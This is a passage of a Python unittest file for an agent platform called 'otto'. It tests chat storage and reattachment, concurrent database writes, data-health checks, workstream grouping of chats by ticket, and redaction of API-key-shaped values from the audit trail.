        self.assertEqual(chats.find_reattach("Add tyler to CODEOWNERS"), "c1")
        # A pending (still in-flight) last reply also counts as unresolved.
        chats.save({"id": "c2", "title": "deploy", "messages": [
            {"role": "user", "text": "Deploy registry"},
            {"role": "otto", "text": "…", "pending": True}]})
        self.assertEqual(chats.find_reattach("Deploy registry"), "c2")

    def test_find_reattach_ignores_resolved_and_ambiguous(self):
        # A chat that already got a clean answer must NOT be reattached to.
        chats.save({"id": "ok", "messages": [
            {"role": "user", "text": "Do X"}, {"role": "otto", "text": "Done."}]})
        self.assertIsNone(chats.find_reattach("Do X"))
        # Two unresolved chats with the same opening request → ambiguous → fresh thread.
        for i in (1, 2):
            chats.save({"id": f"dup{i}", "messages": [
                {"role": "user", "text": "Same ask"},
                {"role": "otto", "text": "⚠️ **Needs human review** — nope."}]})
        self.assertIsNone(chats.find_reattach("Same ask"))
        self.assertIsNone(chats.find_reattach("never asked"))
        self.assertIsNone(chats.find_reattach(""))

    def test_origin_run_id_survives_run_id_being_cleared(self):
        # run_id is the LIVE spinner indicator and gets nulled out the moment a turn finishes
        # (clearRun() client-side, finish_run/append_run server-side) — origin_run_id must stay
        # sticky so a finished run can still be traced back to its chat (user-reported: a
        # completed board card had no Chat button because chat_key was never set for an
        # interactive web-* run, and run_id had already been cleared by the time the board asked).
        chats.save({"id": "web-abc", "run_id": "web-abc", "messages": [
            {"role": "user", "text": "hello"}]})
        self.assertEqual(chats.get("web-abc")["run_id"], "web-abc")
        self.assertEqual(chats.find_by_run_origin("web-abc"), "web-abc")
        # The turn finishes: client sends run_id=null, same as clearRun()/persistChat().
        chats.save({"id": "web-abc", "run_id": None, "messages": [
            {"role": "user", "text": "hello"}, {"role": "otto", "text": "hi"}]})
        self.assertIsNone(chats.get("web-abc")["run_id"])
        self.assertEqual(chats.find_by_run_origin("web-abc"), "web-abc",
                         "origin_run_id must not be cleared along with run_id")

    def test_find_by_run_origin_ignores_ambiguous_and_unknown(self):
        chats.save({"id": "only-one", "run_id": "wid-1", "messages": []})
        self.assertEqual(chats.find_by_run_origin("wid-1"), "only-one")
        self.assertIsNone(chats.find_by_run_origin("never-seen"))
        self.assertIsNone(chats.find_by_run_origin(""))
        self.assertIsNone(chats.find_by_run_origin(None))

    def test_message_round_trip_omits_unset_ts_and_pending(self):
        # Messages live in their own table (issue #103), so read-back REBUILDS each dict — it
        # must not invent `ts: null` / `pending: false` keys the writers never wrote, or a
        # round-tripped chat stops matching what the client and find_reattach() expect.
        chats.save({"id": "m", "title": "t", "messages": [
            {"role": "user", "text": "no ts here"},
            {"role": "otto", "text": "with ts", "ts": "2026-07-29T10:00:00"},
            {"role": "otto", "text": "…", "pending": True, "ts": "2026-07-29T10:00:01"}]})
        msgs = chats.get("m")["messages"]
        self.assertEqual(msgs[0], {"role": "user", "text": "no ts here"})
        self.assertEqual(msgs[1], {"role": "otto", "text": "with ts", "ts": "2026-07-29T10:00:00"})
        self.assertEqual(msgs[2], {"role": "otto", "text": "…", "pending": True,
                                   "ts": "2026-07-29T10:00:01"})
        self.assertEqual(chats.list_summaries()[0]["messages"], 3)   # count, no bodies loaded

    def test_empty_message_text_survives(self):
        # append_run(cid, "", result) writes an empty-string user turn — it must round-trip as
        # "" and not collapse to None (the falsy-omit rule applies to ts/pending only).
        chats.append_run("e", "", "the result")
        msgs = chats.get("e")["messages"]
        self.assertEqual(msgs[0]["text"], "")
        self.assertEqual(msgs[0]["role"], "user")

    def test_concurrent_saves_from_separate_processes(self):
        """server.py and worker.py are separate PROCESSES writing the same db, so save()'s
        read-merge-write runs under storage.tx's BEGIN IMMEDIATE. Two things must hold under real
        contention: no writer errors out with "database is locked", and no write is lost —
        including the `pinned` flag every writer is supposed to carry forward from the prior row."""
        chats.save({"id": "shared", "title": "seed", "messages": []})
        chats.set_pinned("shared", True)
        script = (
            "import sys; sys.path.insert(0, %r)\n"
            "import chats\n"
            "chats._DB = %r\n"
            "n = sys.argv[1]\n"
            # Each process writes its OWN chat and also re-saves the shared one, so the shared
            # row takes concurrent read-merge-write traffic from every process at once.
            "chats.save({'id': 'p' + n, 'title': 'from ' + n,\n"
            "            'messages': [{'role': 'user', 'text': n}]})\n"
            "chats.save({'id': 'shared', 'title': 'touched by ' + n, 'messages': []})\n"
        ) % (os.path.dirname(os.path.abspath(chats.__file__)), chats._DB)
        procs = [subprocess.Popen([sys.executable, "-c", script, str(i)],
                                  stdout=subprocess.PIPE, stderr=subprocess.PIPE)
                 for i in range(8)]
        for p in procs:
            _out, err = p.communicate(timeout=60)
            self.assertEqual(p.returncode, 0, err.decode()[-2000:])

        # Every process's own chat landed (no lost inserts, no lock errors).
        ids = {c["id"] for c in chats.list_summaries()}
        for i in range(8):
            self.assertIn(f"p{i}", ids)
        # The contended row survived as ONE row, still pinned — the merge wasn't lost.
        shared = chats.get("shared")
        self.assertTrue(shared["pinned"])
        self.assertTrue(shared["title"].startswith("touched by"))
        self.assertEqual(sum(c["id"] == "shared" for c in chats.list_summaries()), 1)


class BoardCardTicketTests(unittest.TestCase):
    """A board card is labelled with the ticket it belongs to (`workstreams.card_tickets`)."""

    def test_chat_refs_label_the_card(self):
        self.assertEqual(workstreams.card_tickets("web-ab12-0001", {"acme/api#12", "jira:OPS-3"}),
                         ["acme/api#12", "jira:OPS-3"])

    def test_a_board_run_is_labelled_from_its_wid_against_registered_slugs(self):
        slugs = ["Acme/my-api", "acme/other"]
        for wid in ("gh-issue-7-Acme-my-api", "gh-issue-7-Acme-my-api-r2",
                    "gh-issue-7-acme-my-api-s1", "gh-issue-7-Acme-my-api-r2-s3"):
            self.assertEqual(workstreams.card_tickets(wid, set(), slugs), ["acme/my-api#7"], wid)

    def test_an_unregistered_or_legacy_board_wid_adds_nothing(self):
        self.assertEqual(workstreams.card_tickets("gh-issue-7-x-y", set(), ["acme/api"]), [])
        self.assertEqual(workstreams.card_tickets("gh-issue-7", set(), ["acme/api"]), [])

    def test_board_feeds_tickets_to_the_card_and_the_ui_renders_them(self):
        src = server_src()
        self.assertIn('e["tickets"] = workstreams.card_tickets(', src)
        self.assertIn("ticketChips(it.tickets)", test_support.ui_src())


class DataHealthTests(unittest.TestCase):
    """Store invariants (datahealth.py): each check must FIRE on the drift it names — a check
    that reads green on a broken store is worse than none (2026-11-10: a 38-ref workstream)."""

    def setUp(self):
        import datahealth
        self.dh = datahealth
        self._orig = chats._DB
        self._tmp = tempfile.mkdtemp(prefix="otto-dh-")
        chats._DB = os.path.join(self._tmp, "otto.db")

    def tearDown(self):
        chats._DB = self._orig
        shutil.rmtree(self._tmp, ignore_errors=True)

    def _checks(self):
        return sorted({(f["check"], f["subject"]) for f in self.dh._workstreams()})

    def test_a_consistent_store_reads_clean(self):
        chats.append_run("a", "work on https://github.com/acme/api/issues/1", "ok", title="A")
        chats.append_run("b", "redo https://github.com/acme/api/issues/1", "ok", title="B")
        self.assertIsNotNone((chats.get("a") or {}).get("workstream_id"))
        self.assertEqual(self._checks(), [])

    def test_each_drift_fires(self):
        issues = " ".join(f"https://github.com/acme/api/issues/{n}" for n in range(12))
        chats.append_run("a", f"triage {issues}", "ok", title="A")
        chats.append_run("b", "redo https://github.com/acme/api/issues/1", "ok", title="B")
        wsid = chats.get("a")["workstream_id"]
        with chats._conn() as conn:
            conn.execute("UPDATE workstreams SET refs = ? WHERE id = ?", ('["x/y#1"]', wsid))
            conn.execute("UPDATE chats SET refs = ? WHERE id = ?", ('[]', "b"))
            conn.execute("INSERT INTO workstreams (id, title, refs, created, updated) "
                         "VALUES ('ws-empty', 'Empty', '[]', '', '')")
            conn.execute("UPDATE chats SET workstream_id = 'ws-gone' WHERE id = 'b'")
            conn.commit()
        got = {c for c, _ in self._checks()}
        self.assertEqual(got, {"chat_refs_drift", "ref_sprawl", "dangling_membership",
                               "empty_workstream", "workstream_refs_drift"})

    def _pins(self, cap_exec, installed=("code-reviewer",)):
        import gateway
        import registry
        cfg = {"pool": [{"name": "Opus"}], "cap_exec": cap_exec, "cap_local_exec": {},
               "dangling": {"cap_exec": {}, "cap_local_exec": {}}}
        caps = [mock.Mock() for _ in installed]
        for c, n in zip(caps, installed):
            c.name = n
        return mock.patch.object(gateway, "load", return_value=cfg), \
            mock.patch.object(registry, "load", return_value=caps)

    def test_a_model_pin_naming_no_pool_entry_fires(self):
        a, b = self._pins({"code-reviewer": "Old Opus"})
        with a, b:
            self.assertEqual([(f["check"], f["subject"]) for f in self.dh._models()],
                             [("dangling_model_pin", "code-reviewer")])

    def test_a_pin_on_a_cap_that_is_not_installed_is_orphaned_not_dangling(self):
        """2026-11-11: a renamed plugin left 4 pins under old cap names; reported as "model not in
        the pool", which sent the operator to caps that ran fine, and Admin could not clear them."""
        a, b = self._pins({"old-plugin:cap": "Old Opus", "code-reviewer": "Opus"})
        with a, b:
            self.assertEqual([(f["check"], f["subject"], f["fix"]) for f in self.dh._models()],
                             [("orphaned_model_pin", "old-plugin:cap", "Remove pin")])

    def test_fix_takes_only_a_key_and_applies_the_action_the_check_picked(self):
        import gateway
        a, b = self._pins({"old-plugin:cap": "Old Opus"})
        with a, b, mock.patch.object(gateway, "set_cap_exec") as clear:
            self.assertFalse(self.dh.fix("orphaned_model_pin:cap_exec:nope"))
            self.assertFalse(self.dh.fix(None))
            clear.assert_not_called()
            self.assertTrue(self.dh.fix("orphaned_model_pin:cap_exec:old-plugin:cap"))
            clear.assert_called_once_with("old-plugin:cap", None)
            self.assertNotIn("_apply", json.dumps(self.dh.report()))

    def _overrides(self, caps_over, installed, risks=None):
        import policy
        import registry
        path = os.path.join(self._tmp, "policy.json")
        with open(path, "w") as f:
            json.dump({"capabilities": caps_over, "mcps": {}}, f)
        caps = [mock.Mock() for _ in installed]
        for c, n in zip(caps, installed):
            c.name, c.risk = n, (risks or {}).get(n, "read")
        return path, mock.patch.object(policy, "_PATH", path), \
            mock.patch.object(registry, "load", return_value=caps)

    def test_a_renamed_project_orphans_its_override_and_the_fix_rekeys_it(self):
        """2026-12-18: `aws-cost-report:*` overrides survived the project's re-registration as
        `aws-costs-report:*`, so a `risk: write` cap ran read-only and lost Edit every week."""
        path, a, b = self._overrides(
            {"aws-cost-report:aws-cost-report": {"risk": "write", "enabled": True},
             "code-reviewer": {"risk": "read"}},
            ("aws-costs-report:aws-cost-report", "code-reviewer"))
        with a, b:
            got = self.dh._policy()
            self.assertEqual([(f["check"], f["subject"], f["fix"]) for f in got],
                             [("orphaned_cap_override", "aws-cost-report:aws-cost-report", "Re-key")])
            self.assertTrue(self.dh.fix(got[0]["key"]))
            with open(path) as f:
                caps = json.load(f)["capabilities"]
            self.assertEqual(caps["aws-costs-report:aws-cost-report"]["risk"], "write")
            self.assertNotIn("aws-cost-report:aws-cost-report", caps)
            self.assertEqual(self.dh._policy(), [])

    def test_an_override_with_no_unique_successor_is_only_removable(self):
        """Two caps sharing the bare name, or one already holding its own override, is a guess."""
        _, a, b = self._overrides({"old:cap": {"risk": "write"}, "x:cap": {"risk": "read"}},
                                  ("x:cap", "y:cap", "z:cap"))
        with a, b:
            self.assertEqual([(f["subject"], f["fix"]) for f in self.dh._policy()],
                             [("old:cap", "Remove override")])

    def test_a_bare_name_is_a_different_cap_never_a_rekey(self):
        """A removed user agent `incident` and the plugin's `oncall-toolkit:incident` are two caps."""
        _, a, b = self._overrides({"incident": {"risk": "write"}}, ("oncall-toolkit:incident",))
        with a, b:
            self.assertEqual([f["fix"] for f in self.dh._policy()], ["Remove override"])

    def test_a_rekey_that_would_ungate_a_write_cap_is_never_offered(self):
        _, a, b = self._overrides({"old:deploy": {"risk": "read"}}, ("new:deploy",),
                                  {"new:deploy": "write"})
        with a, b:
            self.assertEqual([f["fix"] for f in self.dh._policy()], ["Remove override"])

    def test_a_workstream_of_many_one_ticket_chats_is_a_project_not_sprawl(self):
        """2026-12-23: a project's 70 ticket chats, one ref each, flagged its workstream with no fix."""
        for n in range(REF := self.dh.REF_SPRAWL + 2):
            chats.append_run(f"c{n}", f"work on https://github.com/acme/api/issues/{n}", "ok", title=f"T{n}")
        wsid = workstreams.create("Project", [f"c{n}" for n in range(REF)])
        self.assertEqual(len(workstreams.get(wsid)["refs"]), REF)
        self.assertEqual(self._checks(), [])

    def test_detaching_a_sprawling_chat_resolves_it(self):
        """A job's old shared thread holds one PR per run; detached, none of them can spread."""
        issues = " ".join(f"https://github.com/acme/api/issues/{n}" for n in range(12))
        chats.append_run("a", f"triage {issues}", "ok", title="A")
        self.assertEqual(self._checks(), [("ref_sprawl", "chat: A")])
        key = next(f["key"] for f in self.dh._workstreams())
        self.assertTrue(self.dh.fix(key))
        with chats._conn() as conn:
            self.assertEqual(conn.execute("SELECT workstream_id FROM chats").fetchone()[0], "")
        self.assertEqual(self._checks(), [])

    def test_a_drifted_workstream_is_repaired_by_its_fix(self):
        chats.append_run("a", "work on https://github.com/acme/api/issues/1", "ok", title="A")
        chats.append_run("b", "redo https://github.com/acme/api/issues/1", "ok", title="B")
        with chats._conn() as conn:
            conn.execute("UPDATE workstreams SET refs = '[\"x/y#1\"]'")
            conn.commit()
        key = next(f["key"] for f in self.dh._workstreams() if f["check"] == "workstream_refs_drift")
        self.assertTrue(self.dh.fix(key))
        self.assertEqual(self._checks(), [])

    def test_changes_only_stays_quiet_on_a_clean_store_and_speaks_on_drift(self):
        """A standing drift is a bug nobody else will report, so the weekly cron must print it."""
        import contextlib
        import io
        import insights

        def run(findings):
            out = io.StringIO()
            with mock.patch.object(insights, "ledger_rows", return_value=([], None)), \
                    mock.patch.object(insights.audit, "iter_audit_entries", return_value=[]), \
                    mock.patch.object(self.dh, "report",
                                      return_value={"findings": findings, "errors": []}), \
                    contextlib.redirect_stdout(out):
                insights.main(["--changes-only"])
            return out.getvalue()
        self.assertEqual(run([]), "")
        self.assertIn("ref_sprawl: W — 38 refs", run([self.dh._finding("ref_sprawl", "W", "38 refs")]))

    def test_the_audit_tab_renders_findings_in_a_data_tab_and_escapes_them(self):
        src = test_support.ui_src()
        self.assertIn('["data","Data",dhn,data]', src)
        self.assertIn("esc(f.subject)", src)
        self.assertIn("data health finding", src)
        self.assertIn('postJSON("/api/data-health/fix",{key:b.dataset.dhfix})', src)
        self.assertIn('toast("fix failed: "+e.message); loadInsights(true)', src)
        self.assertIn('"/api/data-health/fix": Handler._post_data_health_fix', server_src())

    def test_a_raising_check_is_reported_never_fatal(self):
        with mock.patch.object(self.dh, "CHECKS", (("boom", lambda: 1 / 0),
                                                   ("ok", lambda: [self.dh._finding("c", "s", "d")]))):
            r = self.dh.report()
        self.assertEqual([f["check"] for f in r["findings"]], ["c"])
        self.assertEqual(r["errors"][0]["check"], "boom")
        self.assertIn("could not run", self.dh.render_text(r))


class WorkstreamTests(unittest.TestCase):
    """Workstreams group every chat about one ticket/PR (workstreams.py). Display-only, so what
    these pin is the grouping itself: who joins, who must NOT, and that it survives the writers."""

    ISSUE = "https://github.com/acme/api/issues/12"
    PR = "https://github.com/acme/api/pull/40"

    def setUp(self):
        self._orig = chats._DB
        self._tmp = tempfile.mkdtemp(prefix="otto-ws-")
        chats._DB = os.path.join(self._tmp, "otto.db")

    def tearDown(self):
        chats._DB = self._orig
        shutil.rmtree(self._tmp, ignore_errors=True)

    def _ws(self, cid):
        return (chats.get(cid) or {}).get("workstream_id")

    def test_create_files_the_picked_chats_and_refuses_an_empty_one(self):
        chats.append_run("a", f"work on {self.ISSUE}", "done", title="A")
        chats.append_run("b", "unrelated", "done", title="B")
        self.assertIsNone(workstreams.create("X", []), "a workstream with no chat is dropped by gc")
        self.assertIsNone(workstreams.create("", ["a"]))
        self.assertIsNone(workstreams.create("X", ["a", "ghost"]))
        wsid = workstreams.create("Retry work", ["a", "b"])
        self.assertEqual(wsid, self._ws("a"))
        self.assertEqual(wsid, self._ws("b"))
        ws = workstreams.get(wsid)
        self.assertEqual((ws["title"], ws["chats"]), ("Retry work", 2))
        self.assertIn("acme/api#12", ws["refs"])

    def test_the_view_creates_and_deletes(self):
        import server
        src = ui_src()
        self.assertIn('"/api/workstreams/create"', src)
        self.assertIn("+ Add workstream", src)
        self.assertIn("data-wsdel", src)
        self.assertIn("/api/workstreams/create", server._POST_ROUTES)

    def test_clear_keeps_pinned_and_running_chats(self):
        chats.append_run("a", "x", "done", title="A")
        chats.append_run("p", "x", "done", title="P")
        chats.set_pinned("p", True)
        chats.start_run("r", "x", run_id="wf-live")
        self.assertEqual(chats.delete_unpinned(), ["a"])
        self.assertEqual(sorted(c["id"] for c in chats.list_summaries()), ["p", "r"])
        self.assertIn('"/api/chats/clear"', ui_src())

    def test_opening_a_chat_does_not_save_it(self):
        """A save stamps `updated`, the sidebar's sort key: render() on open must never schedule
        one, or a click bumps the chat to the top. The tallies it paints are server-derived."""
        src = ui_src()
        body = src[src.index("function render(){"):]
        body = body[:body.index("\n}\n")]
        self.assertNotIn("persistChat", body)
        self.assertNotIn("led.runs++", src, "a tab must not count runs: the server derives them")

    def test_the_chat_list_searches_titles_and_message_text(self):
        chats.append_run("a", "deploy the bedrock stack", "done", title="Infra")
        chats.append_run("b", "what is 50% of 10_000", "5000", title="Math")
        ids = lambda q: [c["id"] for c in chats.list_summaries(q)]
        self.assertEqual(ids("BEDROCK"), ["a"], "message text, case-insensitive")
        self.assertEqual(ids("math"), ["b"])
        self.assertEqual(ids("50%"), ["b"], "a LIKE wildcard in the query is literal")
        self.assertEqual(ids("_"), ["b"])
        self.assertEqual(sorted(ids("")), ["a", "b"])
        self.assertIn('getJSON("/api/chats?q="', ui_src())

    def test_two_chats_naming_one_ticket_are_grouped_under_the_oldest_title(self):
        chats.append_run("a", f"work on {self.ISSUE}", "done", title="Fix the retry bug")
        self.assertIsNone(self._ws("a"), "one chat alone is not a workstream")
        chats.append_run("b", f"follow up on {self.ISSUE}", "ok", title="follow-up")
        self.assertIsNotNone(self._ws("a"))
        self.assertEqual(self._ws("a"), self._ws("b"))
        ws = workstreams.get(self._ws("a"))
        self.assertEqual(ws["title"], "Fix the retry bug")
        self.assertEqual([i["id"] for i in ws["items"]], ["a", "b"], "timeline is oldest first")

    def test_the_pr_otto_opened_links_a_later_chat_but_a_cited_issue_does_not(self):
        chats.append_run("a", f"work on {self.ISSUE}", f"done\n\n**Opened draft PR** in `api`: {self.PR}")
        chats.append_run("b", f"review {self.PR}", "LGTM")
        self.assertIsNotNone(self._ws("b"))
        self.assertEqual(self._ws("a"), self._ws("b"))
        # A reply that merely CITES another issue is not that work.
        chats.append_run("c", "summarise the week", "see https://github.com/acme/api/issues/99")
        chats.append_run("d", "what is https://github.com/acme/api/issues/99 about?", "...")
        self.assertIsNone(self._ws("d"))

    def test_a_pr_named_in_prose_is_cited_not_opened(self):
        """A daily summary listing the day's PRs gave one chat 28 refs, and research citing
        upstream PRs filed it with strangers (2026-11-10). Only the workflow's own PR line counts."""
        chats.append_run("a", "daily summary", f"Today: merged {self.PR} and https://github.com/x/y/pull/7")
        chats.append_run("b", f"review {self.PR}", "LGTM")
        self.assertIsNone(self._ws("b"))
        with chats._conn() as conn:
            self.assertEqual(workstreams.chat_refs(conn, "a"), set())
        line = "**Updated PR #7** in `y` (the request named it, so this ran on its branch `b`): "
        self.assertEqual([m.group(1) for m in workstreams.OWN_PR.finditer(
            f"x\n{line}https://github.com/x/y/pull/7\n")], ["https://github.com/x/y/pull/7"])

    def test_each_childs_structured_pr_is_appended_once_and_failures_are_skipped(self):
        """A frontman relay and a swarm merge are model prose; without these lines a multi-repo
        swarm's chat recorded none of the PRs it opened."""
        a, b = "https://github.com/acme/api/pull/1", "https://github.com/acme/web/pull/2"
        got = workstreams.with_child_prs("merged", [{"pr": {"pr_url": a}}, RuntimeError("x"),
                                                    {"pr": {"pr_url": b}}, {"pr": {"pr_url": a}}])
        self.assertEqual([m.group(1) for m in workstreams.OWN_PR.finditer(got)], [a, b])
        self.assertEqual(workstreams.with_child_prs(got, [{"pr": {"pr_url": a}}]), got)
        src = test_support.workflow_src()
        self.assertIn("workstreams.with_child_prs(text, [res])", src)        # frontman relay
        self.assertIn("workstreams.with_child_prs(result, results)", src)    # swarm merge

    def test_the_handoff_pr_line_is_built_from_data_and_counts_as_otto_opened(self):
        url = "https://github.com/acme/api/pull/40"
        line = workstreams.handoff_pr_line({"pr": {"pr_url": url}})
        self.assertEqual([m.group(1) for m in workstreams.OWN_PR.finditer(f"relayed\n\n{line}")], [url])
        for bad in ({"pr": {"pr_url": url + " x"}}, {"pr": None}, {}, "boom", None):
            self.assertIsNone(workstreams.handoff_pr_line(bad))

    def test_a_workstreams_refs_shrink_with_its_chats(self):
        """A grow-only union kept every stale ref, and each pulled more chats in (ITP LiteLLM: 38)."""
        chats.append_run("a", f"do {self.ISSUE}", "ok")
        chats.append_run("b", f"redo {self.ISSUE}", "ok")
        chats.append_run("c", "unrelated https://github.com/acme/api/issues/5", "ok")
        wsid = self._ws("a")
        workstreams.assign("c", wsid)
        self.assertIn("acme/api#5", workstreams.get(wsid)["refs"])
        workstreams.assign("c")                                   # taken out again
        self.assertNotIn("acme/api#5", workstreams.get(wsid)["refs"])
        chats.append_run("d", f"again {self.ISSUE} https://github.com/acme/api/issues/6", "ok")
        self.assertIn("acme/api#6", workstreams.get(wsid)["refs"])
        chats.delete("d")                                         # a delete shrinks them too
        self.assertNotIn("acme/api#6", workstreams.get(wsid)["refs"])
        # A stale stored union (the old rule) is cleared by the startup rebuild.
        with chats._conn() as conn:
            conn.execute("UPDATE workstreams SET refs = ? WHERE id = ?", ('["stale/x#1"]', wsid))
            conn.commit()
        workstreams.rebuild()
        self.assertEqual(workstreams.get(wsid)["refs"], sorted(workstreams.refs_of(self.ISSUE)))

    def test_a_side_question_in_a_filed_chat_does_not_widen_its_workstream(self):
        # A link pasted mid-conversation is not the chat's subject: merged into the workstream's
        # refs, every later chat about that issue was silently filed under the wrong topic.
        chats.append_run("a", "is bedrock cheaper?", "ok")
        workstreams.assign("a", title="Bedrock implementation")
        chats.append_run("a", "unrelated: status of https://github.com/acme/infra/issues/1 ?", "ok")
        chats.append_run("b", "triage https://github.com/acme/infra/issues/1", "ok")
        self.assertIsNone(self._ws("b"))

    def test_a_bare_hash_number_is_a_mention_not_a_ref(self):
        chats.append_run("a", "like the one in #12", "ok")
        chats.append_run("b", "same as #12", "ok")
        self.assertIsNone(self._ws("a"))
        self.assertEqual(workstreams.refs_of("fix #12"), set())

    def test_a_browser_save_does_not_wipe_membership(self):
        # _upsert_row is INSERT OR REPLACE: a column missing from its record is reset to NULL.
        chats.append_run("a", f"do {self.ISSUE}", "ok")
        chats.append_run("b", f"redo {self.ISSUE}", "ok")
        wsid = self._ws("a")
        chats.save({"id": "a", "title": "renamed", "messages": [{"role": "user", "text": "hi"}]})
        self.assertEqual(self._ws("a"), wsid)
        chats.set_pinned("a", True)
        self.assertEqual(self._ws("a"), wsid)

    def test_taking_a_chat_out_sticks(self):
        chats.append_run("a", f"do {self.ISSUE}", "ok")
        chats.append_run("b", f"redo {self.ISSUE}", "ok")
        self.assertEqual(workstreams.assign("b"), "")
        chats.append_run("b", f"again {self.ISSUE}", "ok")
        self.assertIsNone(self._ws("b"), "a detached chat was regrouped by its own refs")

    def test_ungrouping_keeps_the_chats_and_does_not_regroup_them(self):
        chats.append_run("a", f"do {self.ISSUE}", "ok")
        chats.append_run("b", f"redo {self.ISSUE}", "ok")
        self.assertTrue(workstreams.delete(self._ws("a")))
        chats.append_run("a", f"more {self.ISSUE}", "ok")
        self.assertIsNotNone(chats.get("a"))
        self.assertIsNone(self._ws("a"))
        self.assertEqual(workstreams.list_all(), [])

    def test_a_chat_matching_two_workstreams_is_left_for_a_human(self):
        other = "https://github.com/acme/api/issues/13"
        chats.append_run("a", f"do {self.ISSUE}", "ok")
        chats.append_run("b", f"redo {self.ISSUE}", "ok")
        chats.append_run("c", f"do {other}", "ok")
        chats.append_run("d", f"redo {other}", "ok")
        chats.append_run("e", f"compare {self.ISSUE} and {other}", "ok")
        self.assertIsNone(self._ws("e"))

    def test_manual_assign_creates_and_moves(self):
        chats.append_run("a", "untracked work", "ok")
        wsid = workstreams.assign("a", title="Q4 cleanup")
        self.assertTrue(wsid.startswith("ws-"))
        self.assertEqual(workstreams.list_all()[0]["title"], "Q4 cleanup")
        self.assertIsNone(workstreams.assign("a", "ws-nope"), "unknown workstream accepted")
        self.assertIsNone(workstreams.assign("ghost", wsid), "unknown chat accepted")

    def test_filed_chats_have_their_own_trim_pool_and_empty_workstreams_go(self):
        with mock.patch.object(chats, "MAX_CHATS", 2), mock.patch.object(chats, "MAX_WORKSTREAM_CHATS", 2):
            chats.append_run("a", f"do {self.ISSUE}", "ok")
            chats.append_run("b", f"redo {self.ISSUE}", "ok")
            for i in range(4):
                chats.save({"id": f"p{i}", "title": "mine", "messages": [{"role": "user", "text": "x"}]})
            self.assertIsNotNone(chats.get("a"), "a person's chats evicted a workstream's")
            chats.append_run("c", f"third {self.ISSUE}", "ok")
            self.assertIsNone(chats.get("a"), "the workstream pool is unbounded")
        chats.delete("b")
        chats.delete("c")
        self.assertEqual(workstreams.list_all(), [])

    def _corpus(self):
        # Rarity is measured against every chat, so pad with unrelated ones.
        for i in range(30):
            chats.append_run(f"pad{i}", f"rotate the logs on host{i} please", "ok", title=f"logs {i}")

    def test_a_chat_sharing_a_rare_word_with_the_name_is_suggested(self):
        self._corpus()
        chats.append_run("a", "is bedrock cheaper for serving the gemma models?", "ok")
        wsid = workstreams.assign("a", title="Bedrock implementation")
        chats.append_run("b", "Is Bedrock capable of serving qwen?", "ok")
        self.assertEqual(workstreams.suggest(["b"]), {"b": {"id": wsid, "title": "Bedrock implementation"}})
        self.assertIsNone(self._ws("b"), "a suggestion must never file the chat by itself")

    def test_a_side_mention_in_a_member_chat_suggests_nothing(self):
        # Live: every vLLM alert was suggested into "Bedrock implementation" through a filed
        # chat's "gemma" — a word from the chat, not from the operator's name for the topic.
        self._corpus()
        chats.append_run("a", "is bedrock cheaper for serving the gemma models?", "ok")
        workstreams.assign("a", title="Bedrock implementation")
        chats.append_run("alert", "Critical: gemma pod restarting", "ok", labels=["event"])
        self.assertEqual(workstreams.suggest(["alert"]), {})

    def test_a_common_word_a_detached_chat_and_a_tie_suggest_nothing(self):
        self._corpus()
        chats.append_run("a", "rotate the logs", "ok")
        workstreams.assign("a", title="Logs rotation")
        chats.append_run("b", "the logs are huge", "ok")
        self.assertEqual(workstreams.suggest(["b"]), {}, "a word in every chat suggested")
        chats.append_run("c", "bedrock pricing", "ok")
        workstreams.assign("c", title="Bedrock")
        chats.append_run("d", "bedrock limits", "ok")
        workstreams.assign("d")
        self.assertEqual(workstreams.suggest(["d"]), {}, "a chat taken out was suggested back")
        chats.append_run("e", "kafka lag", "ok")
        workstreams.assign("e", title="Kafka")
        chats.append_run("g", "redis eviction", "ok")
        workstreams.assign("g", title="Redis")
        chats.append_run("f", "redis and kafka", "ok")      # each word in exactly two chats
        self.assertEqual(workstreams.suggest(["f"]), {}, "a tie picked one")

    def test_a_busy_ingress_cannot_evict_another_origins_workstream_history(self):
        with mock.patch.object(chats, "MAX_WORKSTREAM_CHATS", 2):
            chats.append_run("a", f"do {self.ISSUE}", "ok")
            chats.append_run("b", f"redo {self.ISSUE}", "ok")
            for i in range(5):
                chats.append_run(f"s{i}", f"{self.ISSUE} again?", "ok", labels=["slack"])
            self.assertIsNotNone(chats.get("a"), "a Slack flood evicted a person's workstream chat")
            self.assertIsNone(chats.get("s0"), "the ingress's own workstream pool is unbounded")


class AuditRedactionTests(unittest.TestCase):
    """#6: the trail is immutable, so every value is `privacy.redact`ed as it is written —
    request, result, critique and reason alike. Fixtures use the vendors' REAL key formats."""

    GHP = "ghp_" + "aB3dE5gH7jK9mN1pQ3sT5vX7zA9cE1gI3kM5"
    ANT = "sk-ant-api03-" + "Xy7_Qm2-Lp9Rt4Vw8Zb3Nc6Hd1Jf5Kg0Ms2Pu7Wx4Yz9Ab3Cd8Ef1Gh6Ij2Kl5Mn0Op3Qr7St4Uv9Wx2Yz6Ab1Cd5Ef8G-AbCdEfAA"

    def setUp(self):
        import tempfile
        self._orig = engine._DB
        engine._DB = os.path.join(tempfile.mkdtemp(prefix="otto-audit-redact-"), "otto.db")
        self.cap = registry.Capability("skill", "deploy-status", "desc")
        self.cap.risk = "read"

    def tearDown(self):
        engine._DB = self._orig

    def test_every_written_value_is_scrubbed(self):
        engine._audit("wf-red-0001", f"use {self.GHP} then", self.cap, f"key {self.ANT}", 0.0,
                      attempt=1, critique=f"leaked {self.GHP}", reason=f"failed: {self.ANT}")
        [row] = engine.audit_entries_for("wf-red-0001")
        [content] = engine.content_entries_for("wf-red-0001")
        self.assertEqual(content["request"], "use [redacted] then")
        self.assertEqual(content["result"], "key [redacted]")
        self.assertEqual(content["critique"], "leaked [redacted]")
        self.assertEqual(row["reason"], "failed: [redacted]")
        self.assertEqual((row["workflow"], row["capability"]), ("wf-red-0001", "skill:deploy-status"))

    def test_nothing_reaches_the_raw_table(self):
        # The readers could scrub on the way out; the bytes on disk are what #6 is about.
        import sqlite3
        engine._audit("wf-red-0002", f"use {self.GHP}", self.cap, "ok", 0.0, attempt=1)
        conn = sqlite3.connect(engine._DB)
        try:
            dump = "\n".join(r[0] for t in ("audit", "audit_content")
                              for r in conn.execute(f"SELECT data FROM {t}"))
        finally:
            conn.close()
        self.assertNotIn(self.GHP[:20], dump)

    def test_a_retry_recovers_the_scrubbed_request(self):
        # The accepted cost: a retried run re-runs with the placeholder, never the secret.
        engine._audit("wf-red-0003", f"deploy with {self.GHP}", self.cap, "ok", 0.0, attempt=1)
        self.assertEqual(engine.run_origin("wf-red-0003")[0], "deploy with [redacted]")


class AuditOrderingTests(unittest.TestCase):
